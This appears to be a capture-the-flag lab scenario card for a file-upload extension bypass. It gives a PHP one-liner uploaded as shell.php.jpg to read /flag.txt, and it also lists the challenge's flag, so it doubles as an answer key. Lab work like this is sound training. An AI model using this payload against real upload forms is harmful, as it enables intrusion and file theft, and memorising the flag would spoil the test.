# Scenario 093 — Extension bypass via .php.jpg trick

**Port:** 8093 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** UPLOAD-EXT

Upload `shell.php.jpg` containing `<?php echo file_get_contents('/flag.txt');?>`, fetch `/uploads/shell.php.jpg`.

## Flag
`FLAG{686f2b0f971f0e3657242e0240844e44}`
